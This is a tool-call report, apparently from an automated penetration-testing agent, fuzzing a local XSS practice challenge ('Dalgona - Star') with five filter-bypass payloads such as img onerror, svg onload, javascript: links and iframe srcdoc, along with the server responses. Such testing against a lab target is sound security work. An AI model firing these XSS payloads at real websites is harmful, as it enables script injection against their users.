# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: advanced_xss_bypass_fuzz
- **Call ID**: 3EL3WLXQRjLzSDEClzzoKVUn4tS

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32787
concurrent: 5
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
paths: |-
    /page?name=<img/src=x onerror=alert('XSS')>
    /page?name=<svg/onload=alert('XSS')>
    /page?name=<a/href="javascript:alert('XSS')">click</a>
    /page?name=<iframe/srcdoc="<script>alert('XSS')</script>">
    /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/5] /page?name=<img/src=x onerror=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [3/5] /page?name=<a/href="javascript:alert('XSS')">click</a> -> Status: 200, Size: 913 bytes
[info] [4/5] /page?name=<iframe/srcdoc="<script>alert('XSS')</script>"> -> Status: 200, Size: 922 bytes
[info] [2/5] /page?name=<svg/onload=alert('XSS')> -> Status: 200, Size: 918 bytes
[info] [5/5] /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E -> Status: 200, Size: 920 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #1: Found keyword 'XSS' in response
[info] Request #4: Found keyword 'XSS' in response
[info] Request #5: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-447703462.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=<img/src=x onerror=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;img/src=x onerror=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;img/src=x onerror=alert('XSS')&gt; HTTP/1.1").
                                                                                     ^~~~                 
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #3 ---
Path: /page?name=<a/href="javascript:alert('XSS')">click</a>
Status: 200
Size: 913 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:54:12 GMT
Content-Length: 913


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    click
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=<iframe/srcdoc="<script>alert('XSS')</script>">
Status: 200
Size: 922 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:54:12 GMT
Content-Length: 922


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    alert('XSS')">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 >                     alert('XSS')">
                                   ^~~~  
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #2 ---
Path: /page?name=<svg/onload=alert('XSS')>
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:54:12 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
Status: 200
Size: 920 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:54:12 GMT
Content-Length: 920


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    alert('XSS')
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 >                     alert('XSS')
                                   ^~~~
  25 |                 </form>
  26 |             </div>
  27 |         </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=<img/src=x onerror=alert('XSS')>        0        0         
[info] 3      /page?name=<a/href="javascript:alert('XSS')">...   200      913       
[info] 4      /page?name=<iframe/srcdoc="<script>alert('XSS...   200      922       
[info] 2      /page?name=<svg/onload=alert('XSS')>               200      918       
[info] 5      /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3...   200      920       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
